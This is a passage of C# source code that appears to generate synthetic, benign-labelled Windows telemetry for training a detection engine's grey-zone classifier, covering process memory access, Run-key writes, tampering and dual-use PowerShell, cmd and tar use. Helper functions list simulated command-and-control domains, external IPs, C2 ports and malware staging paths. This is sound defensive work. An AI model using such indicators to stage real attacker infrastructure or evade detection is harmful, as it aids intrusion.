                MakeTrust(true, "Microsoft", @"C:\Windows\System32\services.exe", 750_000, 6, 6.0, false, false, -1, PeSuspiciousImportFlags.None));

            for (int r = 0; r < runs; r++)
            {
                DateTime now = DateTime.UtcNow;
                var tracker = new ProcessRiskTracker(() => now);
                int pid = 30000 + rng.Next(25000);
                string img = $@"C:\Program Files\OemSuite_{r % 3}\{exeName}";
                var prof = PickRealisticBinaryProfile(rng);
                var trust = MakeTrust(true, "ThirdParty", img, prof.FileSizeBytes, prof.SectionCount, prof.MaxEntropy,
                    false, false, -1, prof.CommonImports | PeSuspiciousImportFlags.ProcessEnum);

                var target = sysTargets[r % sysTargets.Length];
                bool isSelfDefense = string.Equals(target.Name, "caesarsensor.exe", StringComparison.OrdinalIgnoreCase);
                uint mask = (r % 2 == 0) ? 0x1F3FFFu : 0x1FFFFFu;
                var memCtx = MakeBaseCtx("Memory", pid, now, exeName, img, trust, servicesParent, rng) with
                {
                    IntegrityLevel = "System",
                    MemoryEventId = 10,
                    TargetPid = isSelfDefense ? 99999 : (800 + r),
                    TargetProcessName = target.Name,
                    TargetImagePath = target.Path,
                    GrantedAccess = $"0x{mask:X}",
                    EffectiveAccessMask = mask,
                    CallTrace = @"C:\Windows\SYSTEM32\ntdll.dll+9e044|C:\Windows\System32\KERNELBASE.dll+2c11a|C:\Program Files\OemSuite_0\" + exeName + "+12ab0"
                };
                EvaluateAndEmit(outLines, engine, tracker, memCtx, family, label: 0, ref seq);

                if (r % 2 == 0)
                {
                    var trClr = new ProcessRiskTracker(() => now);
                    var clrCtx = MakeBaseCtx("DotNetAssemblyLoad", pid + 1, now, exeName, img, trust, servicesParent, rng) with
                    {
                        IntegrityLevel = "System",
                        TargetArtifact = $"OemTelemetry.GeneratedProxy_{r}",
                        ArtifactDetails = "ModuleFlags=0x2, AssemblyID=0x1040"
                    };
                    EvaluateAndEmit(outLines, engine, trClr, clrCtx, family, label: 0, ref seq);
                }
            }
        }

        private static void EmitBenignSignedProcessTampering(List<string> outLines, DeterministicRuleEngine engine, Random rng, ref int seq, string family, string exeName, int runs)
        {
            for (int r = 0; r < runs; r++)
            {
                DateTime now = DateTime.UtcNow;
                var tracker = new ProcessRiskTracker(() => now);
                int pid = 30000 + rng.Next(25000);
                string img = $@"C:\Program Files\HardenedRuntime_{r % 3}\{exeName}";
                var prof = PickRealisticBinaryProfile(rng);
                var trust = MakeTrust(true, "ThirdParty", img, prof.FileSizeBytes, prof.SectionCount, prof.MaxEntropy,
                    false, false, -1, prof.CommonImports);

                var tamperCtx = MakeBaseCtx("ProcessTampering", pid, now, exeName, img, trust, MakeParent(rng, 0.0), rng) with
                {
                    ArtifactDetails = "Image is replaced",
                    HasVerifiedTrustedParent = false,
                    LaunchedViaTrustedJunction = false
                };
                EvaluateAndEmit(outLines, engine, tracker, tamperCtx, family, label: 0, ref seq);
            }
        }

        private static void EmitBenignAdminProgramDataOemHelper(List<string> outLines, DeterministicRuleEngine engine, Random rng, ref int seq, string family, string exeName, int runs)
        {
            for (int r = 0; r < runs; r++)
            {
                DateTime now = DateTime.UtcNow;
                var tracker = new ProcessRiskTracker(() => now);
                int pid = 30000 + rng.Next(25000);
                string img = $@"C:\ProgramData\VendorOem_{r % 3}\Suite\{exeName}";
                var prof = PickRealisticBinaryProfile(rng);
                var trust = MakeTrust(false, "Unsigned", img, prof.FileSizeBytes, prof.SectionCount, prof.MaxEntropy,
                    false, false, -1, prof.CommonImports | PeSuspiciousImportFlags.ProcessEnum | PeSuspiciousImportFlags.NetworkHttp,
                    isFileAdminProtected: true,
                    fileCreationTimeUtc: now.AddDays(-20 - (r % 60)));

                var regCtx = MakeBaseCtx("Registry", pid, now, exeName, img, trust, MakeParent(rng, 0.0), rng) with
                {
                    RegistryEventId = 13,
                    TargetArtifact = $@"HKU\S-1-5-21-1000\Software\Microsoft\Windows\CurrentVersion\Run\OemSuite_{r % 3}",
                    ArtifactDetails = $"\"{img}\" --minimized",
                    SanitizedCommandLine = img,
                    IsRegistryHijackKey = false
                };
                EvaluateAndEmit(outLines, engine, tracker, regCtx, family, label: 0, ref seq);

                var memCtx = MakeBaseCtx("Memory", pid, now, exeName, img, trust, MakeParent(rng, 0.0), rng) with
                {
                    MemoryEventId = 10,
                    TargetPid = 4000 + r,
                    TargetProcessName = "runtimebroker.exe",
                    TargetImagePath = @"C:\Windows\System32\RuntimeBroker.exe",
                    GrantedAccess = "0x1F3FFF",
                    EffectiveAccessMask = 0x1F3FFFu,
                    IsBroadMemorySweep = true,
                    CallTrace = @"C:\Windows\SYSTEM32\ntdll.dll+9e044|C:\Windows\System32\KERNELBASE.dll+21f5e|C:\Windows\assembly\NativeImages_v4.0.30319_64\System\System.ni.dll+41a02|UNKNOWN(00007FF812345678)"
                };
                EvaluateAndEmit(outLines, engine, tracker, memCtx, family, label: 0, ref seq);
            }
        }

        private static void EmitDualUseLolbinBenign(List<string> outLines, DeterministicRuleEngine engine, Random rng, ref int seq, int runs)
        {
            var msTrustPs = MakeTrust(true, "Microsoft", @"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe", 450_000, 6, 5.9, false, false, -1, PeSuspiciousImportFlags.None);
            var msTrustCmd = MakeTrust(true, "Microsoft", @"C:\Windows\System32\cmd.exe", 289_000, 6, 5.7, false, false, -1, PeSuspiciousImportFlags.None);
            var msTrustDotnet = MakeTrust(true, "Microsoft", @"C:\Program Files\dotnet\dotnet.exe", 150_000, 5, 5.8, false, false, -1, PeSuspiciousImportFlags.None);
            var msTrustTar = MakeTrust(true, "Microsoft", @"C:\Windows\System32\tar.exe", 95_000, 5, 5.5, false, false, -1, PeSuspiciousImportFlags.None);

            for (int r = 0; r < runs; r++)
            {
                DateTime now = DateTime.UtcNow;
                int pid = 40000 + rng.Next(20000);

                // 1. Легитимный PowerShell dev/admin скрипт: очистка временного артефакта сборки и HTTPS-запрос к PSGallery/GitHub
                //    (без -Enc, без DownloadString, без AMSI-триггера, без уязвимого родителя).
                {
                    var tr = new ProcessRiskTracker(() => now);
                    string cmd = $@"powershell.exe -NoProfile -File C:\Users\User\source\repos\proj\scripts\build_{r % 4}.ps1";
                    var delCtx = MakeBaseCtx("FileDelete", pid, now, "powershell.exe", @"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe", msTrustPs, MakeParent(rng, 0.0)) with
                    {
                        RawCommandLine = cmd,
                        SanitizedCommandLine = cmd,
                        TargetArtifact = $@"C:\Users\User\AppData\Local\Temp\ps_build_cache_{r}.tmp"
                    };
                    EvaluateAndEmit(outLines, engine, tr, delCtx, "dualuse_ps", label: 0, ref seq);
                }
                {
                    var tr = new ProcessRiskTracker(() => now);
                    string cmd = @"powershell.exe -NoProfile -Command ""Find-Module -Name Pester""";
                    var netCtx = MakeBaseCtx("Network", pid + 1, now, "powershell.exe", @"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe", msTrustPs, MakeParent(rng, 0.0)) with
                    {
                        RawCommandLine = cmd,
                        SanitizedCommandLine = cmd,
                        DestinationIp = "13.107.42.14",
                        DestinationPort = "443",
                        DestinationHostname = "www.powershellgallery.com",
                        RecentDnsDomains = new[] { "www.powershellgallery.com", "api.github.com" },
                        IsPublicExternalIp = true
                    };
                    EvaluateAndEmit(outLines, engine, tr, netCtx, "dualuse_ps", label: 0, ref seq);
                }

                // 2. Легитимный cmd.exe (очистка временных файлов сборки без уязвимого родителя)
                {
                    var tr = new ProcessRiskTracker(() => now);
                    string cmd = $@"cmd.exe /c build_clean.bat --target obj_{r}";
                    var delCtx = MakeBaseCtx("FileDelete", pid + 2, now, "cmd.exe", @"C:\Windows\System32\cmd.exe", msTrustCmd, MakeParent(rng, 0.0)) with
                    {
                        RawCommandLine = cmd,
                        SanitizedCommandLine = cmd,
                        TargetArtifact = $@"C:\Users\User\AppData\Local\Temp\cmake_tmp_{r}.obj"
                    };
                    EvaluateAndEmit(outLines, engine, tr, delCtx, "dualuse_cmd", label: 0, ref seq);
                }

                // 3. Легитимная сборка dotnet.exe
                {
                    var tr = new ProcessRiskTracker(() => now);
                    string cmd = @"dotnet.exe build --configuration Release";
                    var delCtx = MakeBaseCtx("FileDelete", pid + 3, now, "dotnet.exe", @"C:\Program Files\dotnet\dotnet.exe", msTrustDotnet, MakeParent(rng, 0.0)) with
                    {
                        RawCommandLine = cmd,
                        SanitizedCommandLine = cmd,
                        TargetArtifact = $@"C:\Users\User\AppData\Local\Temp\build_obj_{r}.pdb"
                    };
                    EvaluateAndEmit(outLines, engine, tr, delCtx, "dualuse_dotnet", label: 0, ref seq);
                }

                // 4. Легитимная архивация tar.exe
                {
                    var tr = new ProcessRiskTracker(() => now);
                    string cmd = $@"tar.exe -cf C:\Users\User\AppData\Local\Temp\backup_{r}.tar docs";
                    var procCtx = MakeBaseCtx("ProcessCreate", pid + 4, now, "tar.exe", @"C:\Windows\System32\tar.exe", msTrustTar, MakeParent(rng, 0.0)) with
                    {
                        RawCommandLine = cmd,
                        SanitizedCommandLine = cmd
                    };
                    EvaluateAndEmit(outLines, engine, tr, procCtx, "dualuse_tar", label: 0, ref seq);
                }
            }
        }

        // ---------------- PIPELINE EVALUATION & HELPERS ----------------

        private static void EvaluateAndEmit(
            List<string> outLines,
            DeterministicRuleEngine engine,
            ProcessRiskTracker tracker,
            TelemetryEvaluationContext ctx,
            string family,
            int label,
            ref int seq)
        {
            Level1Assessment l1;
            RiskSnapshot risk;
            switch (ctx.EventType)
            {
                case "ProcessCreate": l1 = engine.EvaluateProcessCreate(ctx, tracker, out risk); break;
                case "Network": l1 = engine.EvaluateNetwork(ctx, tracker, out risk); break;
                case "Memory": l1 = engine.EvaluateMemory(ctx, tracker, out risk); break;
                case "ImageLoad": l1 = engine.EvaluateImageLoad(ctx, tracker, out risk); break;
                case "FileCreate": l1 = engine.EvaluateFileCreate(ctx, tracker, out risk); break;
                case "FileDelete": l1 = engine.EvaluateFileDelete(ctx, tracker, out risk); break;
                case "Registry": l1 = engine.EvaluateRegistry(ctx, tracker, out risk); break;
                case "CanaryAccess": l1 = engine.EvaluateCanaryAccess(ctx, tracker, out risk); break;
                case "DotNetAssemblyLoad": l1 = engine.EvaluateDotNetAssemblyLoad(ctx, tracker, out risk); break;
                case "DnsQuery": l1 = engine.EvaluateDnsQuery(ctx, tracker, out risk); break;
                case "AmsiScriptBlock": l1 = engine.EvaluateAmsiOrScriptBlock(ctx, tracker, out risk); break;
                case "ProcessTerminateCorrelation": l1 = engine.EvaluateProcessTerminateCorrelation(ctx, tracker, out risk); break;
                case "ProcessTampering": l1 = engine.EvaluateProcessTampering(ctx, tracker, out risk); break;
                default: return;
            }

            if (l1.Route != Level1Route.GreyZone)
                return;

            float[] features = FeatureExtractorV3.Extract(ctx, risk);
            seq++;
            var row = new
            {
                schema = FeatureExtractorV3.SchemaVersion,
                timestamp_utc = ctx.EventTimestampUtc.ToString("O"),
                incident_id = $"CORPUS_{family}_{seq:D6}",
                event_type = ctx.EventType,
                process_name = ctx.ProcessName,
                image_path = ctx.ImagePath,
                family,
                trust_tier = ctx.Trust.TrustTier,
                l1_route = l1.Route.ToString(),
                l1_rule = l1.RuleId,
                label,
                features
            };

            outLines.Add(JsonSerializer.Serialize(row));
        }

        private static TelemetryEvaluationContext MakeBaseCtx(
            string eventType,
            int pid,
            DateTime now,
            string procName,
            string imagePath,
            FileTrustInfo trust,
            (string Name, string Path, FileTrustInfo Trust)? parent = null,
            Random? rng = null)
        {
            var p = parent ?? ("explorer.exe", @"C:\Windows\explorer.exe",
                MakeTrust(true, "Microsoft", @"C:\Windows\explorer.exe", 5_200_000, 6, 6.2, false, false, -1, PeSuspiciousImportFlags.None));

            // Реалистичная командная строка по умолчанию (в Sysmon CommandLine заполнен и у атак, и у легитимных процессов)
            string defaultCmd = BuildDefaultCommandLine(imagePath, rng);

            return new TelemetryEvaluationContext
            {
                EventType = eventType,
                EventScope = eventType,
                EventTimestampUtc = now,
                Pid = pid,
                StartTimeUtc = now,
                CanActOnPid = true,
                ProcessName = procName.ToLowerInvariant(),
                ImagePath = imagePath,
                RawCommandLine = defaultCmd,
                SanitizedCommandLine = defaultCmd,
                Trust = trust,
                Identity = DetectionCatalog.CreateBinaryIdentity(imagePath, procName, Path.GetFileNameWithoutExtension(procName)),
                ParentPid = 4400,
                ParentStartTimeUtc = now.AddMinutes(-30),
                HasVerifiedParent = true,
                ParentName = p.Name,
                ParentImagePath = p.Path,
                ParentTrust = p.Trust,
                IntegrityLevel = "Medium"
            };
        }

        private static string BuildDefaultCommandLine(string imagePath, Random? rng)
        {
            if (rng == null)
                return $"\"{imagePath}\"";

            int mode = rng.Next(4);
            return mode switch
            {
                0 => $"\"{imagePath}\"",
                1 => $"\"{imagePath}\" --background",
                2 => $"\"{imagePath}\" --config profile.json --quiet",
                _ => $"\"{imagePath}\" /silent /log=app.log"
            };
        }

        private static (string Name, string Path, FileTrustInfo Trust) MakeParent(Random rng, double vulnerableProb)
        {
            if (rng.NextDouble() < vulnerableProb)
            {
                string[] vuln = { "winword.exe", "excel.exe", "chrome.exe", "telegram.exe" };
                string v = vuln[rng.Next(vuln.Length)];
                string path = $@"C:\Program Files\App\{v}";
                return (v, path, MakeTrust(true, "ThirdParty", path, 2_000_000, 6, 6.1, false, false, -1, PeSuspiciousImportFlags.None));
            }
            return ("explorer.exe", @"C:\Windows\explorer.exe",
                MakeTrust(true, "Microsoft", @"C:\Windows\explorer.exe", 5_200_000, 6, 6.2, false, false, -1, PeSuspiciousImportFlags.None));
        }

        private static FileTrustInfo MakeTrust(
            bool isSigned,
            string trustTier,
            string path,
            long fileSize,
            int sections,
            double maxEntropy,
            bool hasOverlay,
            bool hasMotw,
            int motwZone,
            PeSuspiciousImportFlags imports,
            bool isFileAdminProtected = false,
            DateTime fileCreationTimeUtc = default)
        {
            var sig = isSigned
                ? new SignatureInfo(trustTier, trustTier, "", false)
                : SignatureInfo.Unsigned;
            var sf = new BinaryStaticFeatures(
                IsPe: true,
                FileSizeBytes: fileSize,
                PeTimestampRaw: 0x65000000,
                SectionCount: sections,
                MaxSectionEntropy: Math.Round(maxEntropy, 3),
                HasOverlay: hasOverlay,
                HasMotW: hasMotw,
                MotWZoneId: motwZone,
                SuspiciousImports: imports);
            string sha = Convert.ToHexString(System.Security.Cryptography.SHA256.HashData(Encoding.UTF8.GetBytes($"{path}|{fileSize}|{maxEntropy:F3}")));
            return new FileTrustInfo(sha, sig, FileMissingOnDisk: false, StaticFeatures: sf, IsFileAdminProtected: isFileAdminProtected, FileCreationTimeUtc: fileCreationTimeUtc);
        }

        private static string PickStagingPath(Random rng, string exeName)
        {
            string[] roots =
            {
                @"C:\Users\User\AppData\Local\Temp\Stage",
                @"C:\Users\User\Downloads",
                @"C:\Users\Public\Cache",
                @"C:\Users\User\AppData\Roaming\Sync"
            };
            return Path.Combine(roots[rng.Next(roots.Length)], exeName);
        }

        private static string PickNonStagingUserPath(Random rng, string exeName)
        {
            string[] roots =
            {
                @"C:\Users\User\Tools\Runtime",
                @"C:\Users\User\PortableApps\Sync",
                @"C:\Users\User\AppData\Local\Programs\CustomApp",
                @"C:\Games\LauncherTools"
            };
            return Path.Combine(roots[rng.Next(roots.Length)], exeName);
        }

        private static string PickAttackC2Domain(Random rng)
        {
            string[] domains =
            {
                "sync-edge.workers.dev",
                "cdn-assets-eu.example.net",
                "api-telemetry.cloudsync.org",
                "update-node.fastedge.net",
                "hooks-relay.example.com"
            };
            return domains[rng.Next(domains.Length)];
        }

        private static string PickExternalIp(Random rng)
        {
            string[] ips = { "185.220.101.44", "45.142.122.90", "198.51.100.77", "91.214.124.33", "103.145.12.88", "203.0.113.42" };
            return ips[rng.Next(ips.Length)];
        }

        private static string PickC2Port(Random rng)
        {
            string[] ports = { "443", "80", "4444", "8444", "9001", "8081" };
            return ports[rng.Next(ports.Length)];
        }

        private static string PickNonStandardPort(Random rng)
        {
            string[] ports = { "4444", "8444", "9001", "1337", "3333", "6667", "5050" };
            return ports[rng.Next(ports.Length)];
        }
    }
}
